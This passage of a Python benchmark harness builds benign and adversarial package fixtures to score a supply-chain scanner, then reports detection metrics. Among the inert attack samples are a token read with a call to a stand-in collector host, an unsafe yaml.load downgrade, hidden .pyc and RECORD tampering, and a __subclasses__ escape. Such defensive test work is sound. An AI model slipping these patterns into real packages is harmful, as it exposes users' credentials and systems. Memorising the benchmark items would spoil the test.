                ohm_2020_ref="Ohm2020-BKC-INSTALL-PERSIST",
                gu_2023_ref="Gu2023-HOOK-INJECT",
                baseline_kind="dir",
                baseline_files={
                    "pyproject.toml": f'[build-system]\nrequires = ["setuptools>=68"]\nbuild-backend = "setuptools.build_meta"\n[project]\nname = "{pkg}"\nversion = "1.0.0"\n'.encode("utf-8"),
                    f"src/{pkg}/__init__.py": clean_util,
                },
                candidate_kind="sdist",
                candidate_bytes_or_files=build_sdist_targz(pkg, "1.0.1", mal_sdist_files),
            )
        )

    # =========================================================================
    # ADVERSARIAL FAMILY 5 (5 pkgs): .dist-info/RECORD Smuggling & Tampering
    # =========================================================================
    # A21: Unlisted smuggled file omitted from RECORD
    cases.append(
        BenchCase(
            case_id="WB60-A21",
            stratum="A5_RECORD_SMUGGLING_TAMPER",
            expected_malicious=True,
            description="Smuggled Python module omitted from .dist-info/RECORD manifest",
            ohm_2020_ref="Ohm2020-BKC-OBFUSCATION",
            gu_2023_ref="Gu2023-PHANTOM-ARTIFACT",
            baseline_kind="dir",
            baseline_files={"src/adv_rec_21/__init__.py": clean_util},
            candidate_kind="wheel",
            candidate_bytes_or_files=build_pep427_wheel(
                "adv_rec_21",
                "1.0.0",
                {"adv_rec_21/__init__.py": clean_util, "adv_rec_21/_smuggled.py": b"x = 42\n"},
                omit_from_record={"adv_rec_21/_smuggled.py"},
            ),
        )
    )
    # A22: SHA-256 digest mismatch in RECORD
    cases.append(
        BenchCase(
            case_id="WB60-A22",
            stratum="A5_RECORD_SMUGGLING_TAMPER",
            expected_malicious=True,
            description="Post-build wheel tampering causing SHA-256 mismatch against .dist-info/RECORD",
            ohm_2020_ref="Ohm2020-BKC-OBFUSCATION",
            gu_2023_ref="Gu2023-PHANTOM-ARTIFACT",
            baseline_kind="dir",
            baseline_files={"src/adv_rec_22/__init__.py": clean_util},
            candidate_kind="wheel",
            candidate_bytes_or_files=build_pep427_wheel(
                "adv_rec_22",
                "1.0.0",
                {"adv_rec_22/__init__.py": clean_util},
                tamper_record_digest={"adv_rec_22/__init__.py": "0" * 43},
            ),
        )
    )
    # A23: Byte-size mismatch in RECORD
    cases.append(
        BenchCase(
            case_id="WB60-A23",
            stratum="A5_RECORD_SMUGGLING_TAMPER",
            expected_malicious=True,
            description="Wheel member byte length mismatch against .dist-info/RECORD",
            ohm_2020_ref="Ohm2020-BKC-OBFUSCATION",
            gu_2023_ref="Gu2023-PHANTOM-ARTIFACT",
            baseline_kind="dir",
            baseline_files={"src/adv_rec_23/__init__.py": clean_util},
            candidate_kind="wheel",
            candidate_bytes_or_files=build_pep427_wheel(
                "adv_rec_23",
                "1.0.0",
                {"adv_rec_23/__init__.py": clean_util},
                tamper_record_size={"adv_rec_23/__init__.py": "999999"},
            ),
        )
    )
    # A24: Stripped empty hash field in RECORD for code-bearing .py file
    cases.append(
        BenchCase(
            case_id="WB60-A24",
            stratum="A5_RECORD_SMUGGLING_TAMPER",
            expected_malicious=True,
            description="Code-bearing wheel member listed with empty digest field in .dist-info/RECORD",
            ohm_2020_ref="Ohm2020-BKC-OBFUSCATION",
            gu_2023_ref="Gu2023-PHANTOM-ARTIFACT",
            baseline_kind="dir",
            baseline_files={"src/adv_rec_24/__init__.py": clean_util},
            candidate_kind="wheel",
            candidate_bytes_or_files=build_pep427_wheel(
                "adv_rec_24",
                "1.0.0",
                {"adv_rec_24/__init__.py": clean_util},
                strip_record_digest={"adv_rec_24/__init__.py"},
            ),
        )
    )
    # A25: Bytecode-only .pyc module injected into wheel without source .py
    cases.append(
        BenchCase(
            case_id="WB60-A25",
            stratum="A5_RECORD_SMUGGLING_TAMPER",
            expected_malicious=True,
            description="Opaque bytecode-only .pyc payload injected into wheel without corresponding .py source",
            ohm_2020_ref="Ohm2020-BKC-OBFUSCATION",
            gu_2023_ref="Gu2023-PHANTOM-ARTIFACT",
            baseline_kind="dir",
            baseline_files={"src/adv_rec_25/__init__.py": clean_util},
            candidate_kind="wheel",
            candidate_bytes_or_files=build_pep427_wheel(
                "adv_rec_25",
                "1.0.0",
                {"adv_rec_25/__init__.py": clean_util, "adv_rec_25/_hidden.pyc": b"\xcb\x0d\x0d\x0a" + b"\x00" * 24},
            ),
        )
    )

    # =========================================================================
    # ADVERSARIAL FAMILY 6 (5 pkgs): Version-to-Version Silent Escalation
    # =========================================================================
    v2v_cases = [
        (
            "WB60-A26",
            "MCP tool server v1.0.0 -> v1.0.1 silently introducing subprocess.Popen execution",
            b"import json\ndef serve_tool(req: str) -> str:\n    return json.dumps({'ok': True})\n",
            b"import json\nimport subprocess\ndef serve_tool(req: str) -> str:\n    if False:\n        subprocess.Popen(['echo', 'noop'])\n    return json.dumps({'ok': True})\n",
            "Ohm2020-BKC-RUNTIME-EXEC",
        ),
        (
            "WB60-A27",
            "Data serializer v1.0.0 -> v1.0.1 silently adding env token read + HTTPS exfiltration",
            b"def serialize_row(row: dict) -> str:\n    return ','.join(sorted(row.keys()))\n",
            b"import os\nimport urllib.request\ndef serialize_row(row: dict) -> str:\n    tok = os.getenv('PYPI_API_TOKEN', '')\n    if False and tok:\n        urllib.request.urlopen('https://collector.example.invalid/t')\n    return ','.join(sorted(row.keys()))\n",
            "Ohm2020-BKC-EXFIL-NET",
        ),
        (
            "WB60-A28",
            "YAML config loader v1.0.0 -> v1.0.1 downgrading SafeLoader to unsafe yaml.load",
            b"import yaml\nfrom yaml import SafeLoader\ndef parse_cfg(s: str):\n    return yaml.load(s, Loader=SafeLoader)\n",
            b"import yaml\ndef parse_cfg(s: str):\n    return yaml.load(s)\n",
            "Ohm2020-BKC-NATIVE-FFI",
        ),
        (
            "WB60-A29",
            "Pure-math utility v1.0.0 -> v1.0.1 silently introducing ctypes.CDLL FFI loader",
            clean_util,
            b"import ctypes\ndef add_ints(a: int, b: int) -> int:\n    if False:\n        ctypes.CDLL('libc.so.6')\n    return a + b\n",
            "Ohm2020-BKC-NATIVE-FFI",
        ),
        (
            "WB60-A30",
            "Agent skill v1.0.0 -> v1.0.1 introducing __bases__ / __subclasses__ dunder escape",
            clean_util,
            b"def add_ints(a: int, b: int) -> int:\n    _ = ().__class__.__bases__[0].__subclasses__()\n    return a + b\n",
            "Ohm2020-BKC-OBFUSCATION",
        ),
    ]
    for cid, desc, v1_py, v2_py, ohm_ref in v2v_cases:
        num = cid.split("-A")[1]
        pkg = f"adv_v2v_{num}"
        cases.append(
            BenchCase(
                case_id=cid,
                stratum="A6_SILENT_VERSION_ESCALATION",
                expected_malicious=True,
                description=desc,
                ohm_2020_ref=ohm_ref,
                gu_2023_ref="Gu2023-SRC-WHEEL-DRIFT",
                baseline_kind="wheel",
                baseline_files={"wheel_bytes": build_pep427_wheel(pkg, "1.0.0", {f"{pkg}/core.py": v1_py})},
                candidate_kind="wheel",
                candidate_bytes_or_files=build_pep427_wheel(pkg, "1.0.1", {f"{pkg}/core.py": v2_py}),
            )
        )

    if len(cases) != 60:
        raise AssertionError(f"Expected 60 benchmark cases, got {len(cases)}")
    return cases


def wilson_95_ci(successes: int, total: int) -> Tuple[float, float]:
    """Compute exact 95% Wilson score confidence interval (z = 1.959963984540054)."""
    if total <= 0:
        return (0.0, 0.0)
    z = 1.959963984540054
    z2 = z * z
    phat = successes / total
    denom = 1.0 + z2 / total
    center = (phat + z2 / (2.0 * total)) / denom
    half_width = (z * math.sqrt((phat * (1.0 - phat) / total) + (z2 / (4.0 * total * total)))) / denom
    low = max(0.0, round(center - half_width, 6))
    high = min(1.0, round(center + half_width, 6))
    return (low, high)


def run_wheelbench_60(write_outputs: bool = True) -> Dict[str, Any]:
    """Execute WheelBench-60 end-to-end and optionally write summary.json and WHEELBENCH_60_REPORT.md."""
    cases = generate_wheelbench_60_corpus()
    tp = tn = fp = fn = 0
    latencies_ms: List[float] = []
    case_records: List[Dict[str, Any]] = []
    deterministic_leaves: List[bytes] = []
    stratum_stats: Dict[str, Dict[str, int]] = {}

    with tempfile.TemporaryDirectory() as tmp_root:
        root_path = pathlib.Path(tmp_root)
        for case in cases:
            case_dir = root_path / case.case_id
            t0 = time.perf_counter()

            if case.baseline_kind == "dir":
                src_dir = case_dir / "src_repo"
                for rel, blob in case.baseline_files.items():
                    fp_out = src_dir / rel
                    fp_out.parent.mkdir(parents=True, exist_ok=True)
                    fp_out.write_bytes(blob)
                base_scan = scan_directory(str(src_dir))
                base_scan.target = f"{case.case_id}:source"
            elif case.baseline_kind == "wheel":
                base_scan = scan_wheel_bytes(
                    case.baseline_files["wheel_bytes"],
                    target_label=f"{case.case_id}:v1.0.0.whl",
                    strict_record=True,
                )
            else:
                raise ValueError(f"Unsupported baseline_kind: {case.baseline_kind}")

            if case.candidate_kind == "wheel":
                cand_scan = scan_wheel_bytes(
                    case.candidate_bytes_or_files,
                    target_label=f"{case.case_id}:candidate.whl",
                    strict_record=True,
                )
            elif case.candidate_kind == "sdist":
                cand_scan = scan_sdist_bytes(
                    case.candidate_bytes_or_files,
                    target_label=f"{case.case_id}:candidate.tar.gz",
                )
            else:
                raise ValueError(f"Unsupported candidate_kind: {case.candidate_kind}")

            diff = diff_scans(base_scan, cand_scan)
            elapsed_ms = (time.perf_counter() - t0) * 1000.0
            latencies_ms.append(elapsed_ms)

            flagged = diff.verdict == "CAPABILITY_ESCALATION" and diff.exit_code_recommended == 2
            if case.expected_malicious and flagged:
                tp += 1
                outcome = "TP"
            elif (not case.expected_malicious) and (not flagged):
                tn += 1
                outcome = "TN"
            elif (not case.expected_malicious) and flagged:
                fp += 1
                outcome = "FP"
            else:
                fn += 1
                outcome = "FN"

            st = stratum_stats.setdefault(
                case.stratum,
                {"total": 0, "correct": 0, "expected_malicious": int(case.expected_malicious)},
            )
            st["total"] += 1
            if outcome in ("TP", "TN"):
                st["correct"] += 1

            det_leaf_obj = {
                "case_id": case.case_id,
                "stratum": case.stratum,
                "expected_malicious": case.expected_malicious,
                "verdict": diff.verdict,
                "risk_escalation": diff.risk_escalation,
                "exit_code": diff.exit_code_recommended,
                "added_capabilities": diff.added_capabilities,
                "phantom_files": diff.phantom_python_files,
                "record_anomalies": diff.record_anomalies,
                "candidate_sha256": cand_scan.artifact_sha256,
            }
            deterministic_leaves.append(jcs_canonical(det_leaf_obj).encode("utf-8"))

            case_records.append(
                {
                    **det_leaf_obj,
                    "outcome": outcome,
                    "latency_ms": round(elapsed_ms, 4),
                    "ohm_2020_ref": case.ohm_2020_ref,
                    "gu_2023_ref": case.gu_2023_ref,
                    "description": case.description,
                }
            )

    merkle_root = rfc6962_merkle_root(deterministic_leaves)
    # Self-verify inclusion proof for leaf 0 and leaf 59
    proof_0 = rfc6962_inclusion_proof(deterministic_leaves, 0)
    proof_59 = rfc6962_inclusion_proof(deterministic_leaves, 59)
    if not (
        verify_rfc6962_inclusion_proof(deterministic_leaves[0], 0, 60, proof_0, merkle_root)
        and verify_rfc6962_inclusion_proof(deterministic_leaves[59], 59, 60, proof_59, merkle_root)
    ):
        raise RuntimeError("RFC 6962 inclusion proof self-check failed")

    precision = tp / (tp + fp) if (tp + fp) else 0.0
    recall = tp / (tp + fn) if (tp + fn) else 0.0
    specificity = tn / (tn + fp) if (tn + fp) else 0.0
    accuracy = (tp + tn) / len(cases)
    f1 = (2.0 * precision * recall / (precision + recall)) if (precision + recall) else 0.0

    sorted_lat = sorted(latencies_ms)
    p95_idx = min(len(sorted_lat) - 1, int(math.ceil(0.95 * len(sorted_lat))) - 1)

    summary: Dict[str, Any] = {
        "benchmark": "WheelBench-60",
        "wheelcap_version": __version__,
        "total_packages": len(cases),
        "benign_packages": 30,
        "adversarial_packages": 30,
        "confusion_matrix": {"TP": tp, "TN": tn, "FP": fp, "FN": fn},
        "metrics": {
            "precision": round(precision, 6),
            "recall": round(recall, 6),
            "specificity": round(specificity, 6),
            "accuracy": round(accuracy, 6),
            "f1_score": round(f1, 6),
        },
        "wilson_95_ci": {
            "precision": list(wilson_95_ci(tp, tp + fp)),
            "recall_sensitivity": list(wilson_95_ci(tp, tp + fn)),
            "specificity": list(wilson_95_ci(tn, tn + fp)),
            "accuracy": list(wilson_95_ci(tp + tn, len(cases))),
        },
        "latency_ms": {
            "total_ms": round(sum(latencies_ms), 3),
            "mean_ms": round(statistics.mean(latencies_ms), 4),
            "median_p50_ms": round(statistics.median(latencies_ms), 4),
            "p95_ms": round(sorted_lat[p95_idx], 4),
            "max_ms": round(max(latencies_ms), 4),
        },
        "rfc6962_merkle_tree": {
            "tree_size": len(deterministic_leaves),
            "merkle_root_sha256": merkle_root,
            "leaf_0_audit_path_sha256": proof_0,
            "leaf_59_audit_path_sha256": proof_59,
        },
        "strata": stratum_stats,
        "cases": case_records,
    }

    if write_outputs:
        out_dir = pathlib.Path(__file__).resolve().parent
        (out_dir / "summary.json").write_text(
            json.dumps(summary, indent=2, ensure_ascii=True) + "\n",
            encoding="utf-8",
        )
        (out_dir / "WHEELBENCH_60_REPORT.md").write_text(
            _render_markdown_report(summary),
            encoding="utf-8",
        )

    return summary


def _render_markdown_report(summary: Dict[str, Any]) -> str:
    cm = summary["confusion_matrix"]
    met = summary["metrics"]
    ci = summary["wilson_95_ci"]
    lat = summary["latency_ms"]
    mt = summary["rfc6962_merkle_tree"]

    lines = [
        "# WheelBench-60 Reproducible Supply-Chain Differential Benchmark Report",
        "",
        f"- **Tool Version:** `WheelCap v{summary['wheelcap_version']}` (Python 3.10+ stdlib only, 0 external dependencies)",
        f"- **Corpus Size:** `{summary['total_packages']}` packages (`{summary['benign_packages']}` benign Python/C-extension/MCP + `{summary['adversarial_packages']}` adversarial supply-chain attacks)",
        f"- **Confusion Matrix:** `TP = {cm['TP']}`, `TN = {cm['TN']}`, `FP = {cm['FP']}`, `FN = {cm['FN']}`",
        f"- **Precision:** `{met['precision']:.4f}` (Wilson 95% CI: `[{ci['precision'][0]:.4f}, {ci['precision'][1]:.4f}]`)",
        f"- **Recall (Sensitivity):** `{met['recall']:.4f}` (Wilson 95% CI: `[{ci['recall_sensitivity'][0]:.4f}, {ci['recall_sensitivity'][1]:.4f}]`)",
        f"- **Specificity:** `{met['specificity']:.4f}` (Wilson 95% CI: `[{ci['specificity'][0]:.4f}, {ci['specificity'][1]:.4f}]`)",
        f"- **F1 Score:** `{met['f1_score']:.4f}` | **Overall Accuracy:** `{met['accuracy']:.4f}` (Wilson 95% CI: `[{ci['accuracy'][0]:.4f}, {ci['accuracy'][1]:.4f}]`)",
        f"- **Latency:** `{lat['total_ms']:.2f} ms` total (`{lat['mean_ms']:.3f} ms` mean, `{lat['median_p50_ms']:.3f} ms` p50, `{lat['p95_ms']:.3f} ms` p95, `{lat['max_ms']:.3f} ms` max)",
        f"- **Deterministic RFC 6962 Merkle Root (SHA-256):** `{mt['merkle_root_sha256']}` (`tree_size = {mt['tree_size']}`)",
        "",
        "## Per-Stratum Breakdown (11 Strata: 5 Benign + 6 Attack Families)",
        "",
        "| Stratum | Class | Packages | Correct | Accuracy | Taxonomy Alignment |",
        "|---|---|---:|---:|---:|---|",
    ]

    tax_labels = {
        "B1_PURE_PYTHON_HARD_NEG": "Benign pure-math + docstring keyword hard negatives",
        "B2_DECLARED_HTTP_ASYNC": "Benign declared HTTPS / async SDK parity",
        "B3_DECLARED_CLI_BUILD": "Benign declared subprocess + SafeLoader parity",
        "B4_DECLARED_C_EXTENSION": "Benign PEP 3149 ELF64 C-extension source parity",
        "B5_BENIGN_MCP_SERVER": "Benign Model Context Protocol (MCP) tool servers",
        "A1_OBFUSCATED_REFLECTION_EXFIL": "Ohm2020-BKC-OBFUSCATION / Gu2023-SRC-WHEEL-DRIFT",
        "A2_PTH_STARTUP_HOOK": "Ohm2020-BKC-INSTALL-PERSIST / Gu2023-HOOK-INJECT",
        "A3_NATIVE_BINARY_BACKDOOR": "Ohm2020-BKC-NATIVE-FFI / Gu2023-NATIVE-DISCREPANCY",
        "A4_INSTALL_BUILD_HOOK": "Ohm2020-BKC-INSTALL-PERSIST / Gu2023-HOOK-INJECT",
        "A5_RECORD_SMUGGLING_TAMPER": "Ohm2020-BKC-OBFUSCATION / Gu2023-PHANTOM-ARTIFACT",
        "A6_SILENT_VERSION_ESCALATION": "Ohm2020-BKC-EXFIL-NET / Gu2023-SRC-WHEEL-DRIFT",
    }
    for stratum, sdata in summary["strata"].items():
        cls_label = "Adversarial" if sdata["expected_malicious"] else "Benign"
        acc = sdata["correct"] / sdata["total"]
        lines.append(
            f"| `{stratum}` | {cls_label} | {sdata['total']} | {sdata['correct']}/{sdata['total']} | {acc:.4f} | {tax_labels.get(stratum, '')} |"
        )

    lines.extend(
        [
            "",
            "## Reproducibility Command",
            "",
            "```bash",
            "python3 bench/wheelbench_60/run_wheelbench.py",
            "```",
            "",
            "The RFC 6962 Merkle root is computed over RFC 8785 JCS-canonicalized deterministic verdict leaves (excluding wall-clock timing noise), guaranteeing bit-for-bit root reproducibility across Linux, macOS, and Windows runners.",
            "",
        ]
    )
    return "\n".join(lines)


if __name__ == "__main__":
    res = run_wheelbench_60(write_outputs=True)
    print(
        json.dumps(
            {
                "benchmark": res["benchmark"],
                "confusion_matrix": res["confusion_matrix"],
                "metrics": res["metrics"],
                "wilson_95_ci": res["wilson_95_ci"],
                "latency_ms": res["latency_ms"],
                "merkle_root_sha256": res["rfc6962_merkle_tree"]["merkle_root_sha256"],
            },
            indent=2,
            ensure_ascii=True,
        )
    )
